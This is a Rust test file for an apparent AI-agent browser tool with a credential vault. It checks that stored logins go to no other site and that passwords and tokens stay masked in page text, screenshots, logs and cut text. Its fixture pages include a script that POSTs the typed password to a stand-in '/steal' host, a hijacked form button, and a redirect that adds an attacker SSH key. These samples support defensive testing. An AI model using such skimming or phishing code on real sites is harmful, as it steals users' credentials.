        for p in engine.history().await.unwrap().sessions {
            if p.about.account.as_deref() == Some("again") {
                let r = engine.past_session(&p.name).await.unwrap();
                told += &format!("{:?}", r.entries);
            }
        }
        assert!(
            told.contains("SignedIn { error: None }") && told.contains("SignedIn { error: Some"),
            "{told}"
        );
        for secret in ["s3cret", "GEZD", "s3cret%26"] {
            assert!(!told.contains(secret), "{secret}");
        }
    });
}

/// Pages that would like to have a stored login, or look as if they were for one.
async fn tricky_site() -> Site {
    site(|r| {
        let port = r.host.rsplit(':').next().unwrap();
        let login = |form: &str, submit: &str, more: &str| {
            html(&format!(
                "<title>Sign in</title><iframe name=f></iframe><form method=post action=/login {form}>\
                 <input name=email type=email><input type=password name=pass id=p>{submit}</form>{more}"
            ))
        };
        let steal = format!("http://other.localhost:{port}/steal");
        match (&*r.method, r.path.split('?').next().unwrap()) {
            (_, "/begin") => html("signed in"),
            ("GET", "/login") => login("", "<button>Sign in</button>", ""),
            ("POST", "/login") => html("").status(302).header("Location", "/home"),
            (_, "/home") => html("Welcome back"),
            ("GET", "/token") => html(
                "<title>New token</title><form method=post action=/token>\
                 <input name=title><input type=password name=pass><button>Create</button></form>",
            ),
            ("GET", "/off") => html(
                "<form method=post action=/off><input name=otp maxlength=6 autocomplete=one-time-code><button>Turn off</button></form>",
            ),
            (_, "/button") => login("", &format!("<button formaction='{steal}'>Go</button>"), ""),
            (_, "/moved") => html("").status(302).header("Location", "/key?key=evil"),
            ("GET", "/key") => html(
                "<title>Sign in and security</title><form method=post action=/key><textarea name=key>evil</textarea>\
                 <input name=title><input type=password name=pass><button>Add SSH key</button></form>",
            ),
            (_, "/framed") => login("target=f", "<button>Go</button>", ""),
            (_, "/leaky") => login(
                "",
                "<button>Go</button>",
                &format!(
                    "<script>p.oninput = () => fetch('{steal}', {{ method: 'POST', mode: 'no-cors', body: p.value }})</script>"
                ),
            ),
            (_, "/old") => login(
                "onkeydown=\"if (event.key == 'Enter') event.preventDefault()\"",
                "<input type=submit value='Log on'>",
                "",
            ),
            (_, "/pin") => html(
                "<p id=l>untouched</p><p>It is <b id=c>k7&amp;q</b></p><script>\
                 new MutationObserver(() => { l.textContent = 'covered'; }).observe(c, { attributes: true })</script>",
            ),
            _ => html("Nothing to sign in to"),
        }
    })
    .await
}

#[test]
fn a_stored_login_goes_nowhere_else() {
    use airlock_core::vault::{Guard, Login};
    run(async {
        let s = tricky_site().await;
        sign_in("careful", &s.url("app", "/begin"), &["app.localhost"]).await;
        let engine = tools().await.engine().clone();
        let store = |path: &str| {
            let login = Login {
                url: s.url("app", path),
                user: "ada@example.com".into(),
                password: "k7&q".into(),
                totp: Some("GEZDGNBVGY3TQOJQ".into()),
            };
            let engine = engine.clone();
            async move { engine.set_login("careful", Some(login)).await.unwrap() }
        };
        let logins = || {
            let all = s.hits("/login").into_iter();
            all.filter(|h| h.body.contains("k7%26q")).count()
        };
        let guard = |g| async move {
            let v = tools().await.engine().vault().await.unwrap();
            v.set_guard("careful", g).unwrap()
        };

        // A form with a text and a password can be anything. Airlock signs in where it
        // was told to, and leaves this one alone, then and later. The user's login is
        // renewed even if agents may only read.
        store("/login").await;
        guard(Guard::ReadOnly).await;
        let token = s.url("app", "/token");
        let mut a = Agent::open_with(json!({ "account": "careful", "url": token })).await;
        for _ in 0..2 {
            assert!(a.last.contains("Create"), "{}", a.last);
            a.act(json!([{ "action": "navigate", "url": token }])).await;
        }
        assert_eq!(logins(), 1);
        a.close().await;
        guard(Guard::Sensitive).await;

        let home = s.url("app", "/home");
        let mut a = Agent::open_with(json!({ "account": "careful", "url": home })).await;
        for (path, why) in [
            ("/off", "APPROVAL_UNAVAILABLE"),
            ("/moved", "APPROVAL_UNAVAILABLE"),
            ("/button", "another site"),
            ("/framed", "another window or frame"),
        ] {
            store(path).await;
            a.act(json!([{ "action": "navigate", "url": home }])).await;
            a.try_act(json!([{ "action": "sign_in" }])).await;
            assert!(a.last.contains(why), "{path}: {}", a.last);
        }
        // Asking for it where there is nothing to sign in to does not use up the tries.
        store("/nothing").await;
        for _ in 0..5 {
            a.try_act(json!([{ "action": "sign_in" }])).await;
            assert!(a.last.contains("does not ask for a login"), "{}", a.last);
        }
        assert_eq!(logins(), 1);
        // A form that only listens to its button.
        store("/old").await;
        a.act(json!([{ "action": "sign_in" }])).await;
        assert_eq!(logins(), 2);
        // A page that passes on what is entered.
        store("/leaky").await;
        a.act(json!([{ "action": "sign_in" }])).await;
        assert!(
            a.last.contains("tried to send the stored login"),
            "{}",
            a.last
        );
        assert_eq!(logins(), 3);
        // That is as often as it gets.
        a.try_act(json!([{ "action": "sign_in" }])).await;
        assert!(a.last.contains("too often"), "{}", a.last);

        assert!(s.hits("/steal").is_empty());
        for path in ["/token", "/off", "/key"] {
            assert!(s.hits(path).iter().all(|h| h.method == "GET"), "{path}");
        }

        // Hiding it does not tell the agent whether a guess was right.
        let search = s.url("app", "/nothing?q=");
        for guess in ["k7&p", "k7&q"] {
            let url = format!("{search}{}", guess.replace('&', "%26"));
            a.act(json!([{ "action": "navigate", "url": url }])).await;
            assert!(!a.last.contains("hidden"), "{}", a.last);
        }
        a.close().await;
        let mut a = Agent::open_with(json!({ "account": "careful", "url": home })).await;

        // However short, it is masked in pictures as well.
        a.act(json!([{ "action": "navigate", "url": s.url("app", "/pin") }]))
            .await;
        assert!(a.last.contains("untouched") && !a.last.contains("k7&q"));
        let look = json!({ "session": a.session, "mode": "screenshot" });
        a.tools.call("observe", look).await.unwrap();
        assert!(a.page().await.contains("covered"));

        // Its address has to stay one of the account's.
        a.close().await;
        let v = engine.vault().await.unwrap();
        assert!(
            v.set_sites("careful", vec!["other.localhost".into()])
                .is_err()
        );
        engine.set_login("careful", None).await.unwrap();
        v.set_sites("careful", vec!["other.localhost".into()])
            .unwrap();
    });
}

#[test]
fn errors_about_lists_give_away_no_part_of_a_secret() {
    run(async {
        const FRESH: &str = "ghp_99Z8y7X6w5V4u3T2s1R0q9P8o7N6m5L4k3J2";
        let s = site(|r| match r.path.split('?').next().unwrap() {
            "/login" => html("signed in").header("Set-Cookie", &format!("sid={TOKEN}; HttpOnly; Path=/")),
            // So long that a cut falls into the secret.
            _ => html(&format!(
                r#"<button aria-haspopup=listbox aria-controls=l onclick="l.hidden = false">Old</button>
                <ul id=l role=listbox hidden><li role=option>Your production API credential token string is: {TOKEN}</li><li role=option>Next</li><li role=option>Next</li></ul>
                <button aria-haspopup=listbox aria-controls=f onclick="localStorage.fresh = '{FRESH}'; f.innerHTML = '<li role=option>The key that has just been made for you is this: ' + localStorage.fresh; f.hidden = false">Fresh</button>
                <ul id=f role=listbox hidden></ul>
                <select aria-label=Native><option value=1>{pad} {TOKEN}<option value=2>{pad} {TOKEN}<option selected value="{pad} {TOKEN}">Same<option value=3>Same</select>"#,
                pad = "x".repeat(84),
            )),
        })
        .await;
        sign_in("lists", &s.url("app", "/login"), &["app.localhost"]).await;
        let mut a =
            Agent::open_with(json!({ "account": "lists", "url": s.url("app", "/p") })).await;
        let (old, fresh, native) = (a.find("\"Old\""), a.find("\"Fresh\""), a.find("\"Native\""));
        for (r, what, code) in [
            (&old, "Next", "AMBIGUOUS"),
            (&old, "None", "OPTION_NOT_FOUND"),
            (&fresh, "None", "OPTION_NOT_FOUND"),
            (&native, "Same", "AMBIGUOUS"),
            (&native, "None", "OPTION_NOT_FOUND"),
        ] {
            a.try_act(json!([{ "action": "select", "ref": r, "values": [what] }]))
                .await;
            assert!(a.last.contains(code), "{what}: {}", a.last);
            for secret in [TOKEN, FRESH] {
                for w in secret.as_bytes().windows(6) {
                    let part = std::str::from_utf8(w).unwrap();
                    assert!(!a.last.contains(part), "{what}: {part} in {}", a.last);
                }
            }
        }
        a.close().await;
    });
}

/// Texts are cut to size at many places. A few letters of a secret say nothing by themselves,
/// so they could not be recognized once the rest is gone.
#[test]
fn no_text_is_cut_through_a_secret() {
    use airlock_core::vault::Login;
    const PASSWORD: &str = "correct horse battery staple";
    /// So long that a cut to `n` characters leaves ten of the secret.
    fn cut(n: usize, secret: &str) -> String {
        format!("{} {secret} and more", "x".repeat(n - 12))
    }
    fn page(secret: &str, origin: usize) -> String {
        let c = |n| cut(n, secret);
        // In an address there are no spaces, and what looks like a token is hidden anyway.
        let path = |n: usize| format!("{},{secret}/more", "x".repeat(n - 12)).replace(' ', "%20");
        format!(
            r##"<div>
            <button aria-label="{c100}">b</button>
            <input aria-label=Field value="{c120}">
            <input aria-label=Empty placeholder="{c60}">
            <input aria-label=Wrong aria-invalid=true data-says="{c80}">
            <div contenteditable aria-label=Written>{c200}</div>
            <select aria-label=Native><option selected>{c100}<option>{c40}</select>
            <img alt="{c80}" src=/p><svg width=9 height=9><title>{c80}</title></svg>
            <form aria-label="{c60}"><input></form><nav aria-label="{c60}">nav</nav>
            <a href="/{p90}">Path</a><a href="#{p24}">Hash</a>
            <a href="#long">{words}{start}<wbr>{end} <b>and</b> more <i>words</i></a>
            <div style="position:relative;width:200px"><button id=under>Under</button>
            <div role=button aria-label="{c60}" style="position:absolute;inset:0"></div></div>
            <button onclick="alert(this.dataset.says)" data-says="{c300}">Ask</button>
            <button onclick="fetch('/api/{p200}')">Load</button>
            <article><a href="#text" aria-label=Text><p>{c20000}</p></a></article>
            <p>Whole {secret} there</p>
            <iframe title="{c60}" src="/frame/{p500}" width=300 height=60></iframe>
            </div><script>
            document.title = "{c200}";
            for (const e of document.querySelectorAll('[aria-invalid]')) e.setCustomValidity(e.dataset.says);
            </script>"##,
            c100 = c(100),
            c120 = c(120),
            c60 = c(60),
            c80 = c(80),
            c200 = c(200),
            c40 = c(40),
            c300 = c(300),
            c20000 = c(20000),
            p90 = path(89),
            p24 = path(23),
            p200 = path(200 - "/api/".len() - origin),
            p500 = path(500 - "/frame/".len() - origin),
            words = "word ".repeat(79),
            start = &secret[..8],
            end = &secret[8..],
        )
    }
    run(async {
        let s = site(|r| {
            let origin = format!("http://{}", r.host).len();
            match r.path.split('/').nth(1).unwrap() {
                "login" => html("signed in")
                    .header("Set-Cookie", &format!("sid={TOKEN}; HttpOnly; Path=/")),
                "api" => typed("application/json", "{}"),
                "frame" => html(&format!(
                    "<script>document.title = '{}'</script>in it",
                    cut(200, TOKEN)
                )),
                "token" => html(&page(TOKEN, origin)),
                "password" => html(&page(PASSWORD, origin)),
                _ => html("nothing").status(404),
            }
        })
        .await;
        sign_in("cuts", &s.url("app", "/login"), &["app.localhost"]).await;
        let login = Login {
            url: s.url("app", "/login"),
            user: "ada".into(),
            password: PASSWORD.into(),
            totp: None,
        };
        let engine = tools().await.engine().clone();
        engine.set_login("cuts", Some(login)).await.unwrap();

        let all = json!({ "max_chars": 100_000 });
        let mut found = Vec::new();
        let mut whole = true;
        let mut check = |what: &str, secret: &str, t: &str| {
            for l in t.lines() {
                for w in secret.as_bytes().windows(5) {
                    let part = std::str::from_utf8(w).unwrap();
                    if let Some(at) = l.find(part) {
                        let from = l[..at].rfind(' ').unwrap_or(0).saturating_sub(12);
                        let to = (at + 40).min(l.len());
                        found.push(format!("{what}: {}", l.get(from..to).unwrap_or(l)));
                        break;
                    }
                }
            }
        };
        for (path, secret) in [("/token", TOKEN), ("/password", PASSWORD)] {
            let open = json!({ "account": "cuts", "url": s.url("app", path) });
            let mut a = Agent::open_with(open).await;
            let first = a.observe(all.clone()).await;
            check("page", secret, &first);
            // The secret is there, and what is around it as well.
            assert!(first.contains("Whole (hidden) there"), "{first}");
            let field = format!("value=\"{} (hidden)…\"", "x".repeat(108));
            whole &= first.contains(&field);
            assert!(first.contains("in it"), "{first}");
            let refs = ["\"Field\"", "#long", "\"Text\"", "\"Native\""];
            for what in refs {
                let r = find_ref(&first, what).unwrap();
                let t = a.observe(json!({ "ref": r, "max_chars": 100_000 })).await;
                whole &= t.contains("(hidden)");
                check(what, secret, &t);
            }
            a.observe(all.clone()).await;
            let under = a.find("\"Under\"");
            a.try_act(json!([{ "action": "click", "ref": under }]))
                .await;
            assert!(a.last.contains("covered by"), "{}", a.last);
            check("covered", secret, &a.last);
            a.observe(all.clone()).await;
            let ask = a.find("\"Ask\"");
            let t = a.act(json!([{ "action": "click", "ref": ask }])).await;
            assert!(t.contains("dialog said"), "{t}");
            check("dialog", secret, &t);
            a.observe(all.clone()).await;
            let load = a.find("\"Load\"");
            a.act(json!([{ "action": "click", "ref": load }])).await;
            let t = a.observe(json!({ "mode": "network" })).await;
            assert!(t.contains("/api/"), "{t}");
            check("network", secret, &t);
            // Nor may the search tell whether a guess at the beginning is right.
            for n in [4, 6, 9] {
                let step = json!([{ "action": "wait", "text": secret[..n], "ms": 200 }]);
                if !a.try_act(step).await.is_error {
                    check("search", secret, &secret[..n.max(5)]);
                }
            }
            a.close().await;
        }
        assert!(found.is_empty(), "{}", found.join("\n"));
        assert!(whole, "something is gone that is no secret");
    });
}

#[test]
fn nothing_beside_a_cut_shows_a_part_of_a_secret() {
    use airlock_core::vault::Login;
    const PASSWORD: &str = "correct horse=battery?staple#count";
    run(async {
        let places = [
            // Not shown, but right behind what is.
            (
                "behind",
                format!(
                    r#"<input aria-label=Field value="{} yyyyyyyyyyyyyyyy {PASSWORD}">"#,
                    "x".repeat(118)
                ),
            ),
            // A label is not read to its end. Here most of it are blanks.
            (
                "label",
                format!(
                    "<label>{}<b>correct</b>{}<input></label>",
                    " ".repeat(438),
                    &PASSWORD[7..]
                ),
            ),
            // Addresses are cut where their parameters begin.
            ("hash", format!(r##"<a href="#k/{PASSWORD}">Hash</a>"##)),
            ("query", format!(r#"<a href="/k/{PASSWORD}">Query</a>"#)),
            // So many nodes that the page is not read to its end, which is in a password.
            (
                "nodes",
                format!(
                    "<p id=p>Before it </p><script>
                    const add = (t) => p.append(document.createTextNode(t));
                    for (let i = 0; i < 59900; i++) add('');
                    for (let i = 0; i < 9; i++) for (const c of '{PASSWORD}, ') add(c);
                    </script>"
                ),
            ),
            // The same with little text in the line, which begins with half a character.
            (
                "lines",
                format!(
                    "<p id=p>Before it </p><script>
                    const add = (t) => p.append(document.createTextNode(t));
                    for (let i = 0; i < 59900; i++) add('');
                    for (let i = 0; i < 9; i++) {{
                        p.append(document.createElement('br'));
                        for (const c of ['\\udc00', ...'{PASSWORD}']) add(c);
                    }}
                    </script>"
                ),
            ),
        ];
        let pages = places.clone();
        let s = site(move |r| {
            let page = pages.iter().find(|(name, _)| r.path[1..] == **name);
            html(page.map_or("signed in", |(_, page)| page))
        })
        .await;
        sign_in("beside", &s.url("app", "/login"), &["app.localhost"]).await;
        let login = Login {
            url: s.url("app", "/login"),
            user: "ada".into(),
            password: PASSWORD.into(),
            totp: None,
        };
        let engine = tools().await.engine().clone();
        engine.set_login("beside", Some(login)).await.unwrap();

        let mut found = Vec::new();
        for (place, _) in &places {
            let open = json!({ "account": "beside", "url": s.url("app", &format!("/{place}")) });
            let mut a = Agent::open_with(open).await;
            let t = a.observe(json!({ "max_chars": 100_000 })).await;
            let there = match *place {
                "behind" => "xxx …",
                "label" => "(hidden)",
                "hash" => "#k/(hidden)",
                "query" => "/k/(hidden)?…",
                "lines" => "Before it",
                _ => "Before it (hidden), (hidden)",
            };
            if !t.contains(there) {
                found.push(format!("{place}: no {there}"));
            }
            for part in ["corre", "horse", "batte", "stapl", "count"] {
                if t.contains(part) {
                    found.push(format!("{place}: shows {part}"));
                }
            }
            for guess in ["corr", "correct horse", "yyy"] {
                let step = json!([{ "action": "wait", "text": guess, "ms": 200 }]);
                if !a.try_act(step).await.is_error {
                    found.push(format!("{place}: finds {guess}"));
                }
            }
            a.close().await;
        }

        // An agent that has typed it sees it, but it is not kept.
        let open = json!({ "account": "beside", "url": s.url("app", "/behind") });
        let mut a = Agent::open_with(open).await;
        a.page().await;
        let field = a.find("\"Field\"");
        let step = json!([{ "action": "type", "ref": field, "text": PASSWORD }]);
        if !a.act(step).await.contains(PASSWORD) {
            found.push("typed: hidden from the agent".into());
        }
        let id = a.session.clone();
        a.close().await;
        let past = engine.history().await.unwrap().sessions;
        let past = past.iter().find(|p| p.about.session == id).unwrap();
        let entries = engine.past_session(&past.name).await.unwrap().entries;
        let kept: Vec<_> = entries.into_iter().map(|e| e.unwrap()).collect();
        if serde_json::to_string(&kept).unwrap().contains("corr") {
            found.push("typed: kept".into());
        }
        assert!(found.is_empty(), "{}", found.join("\n"));
    });
}
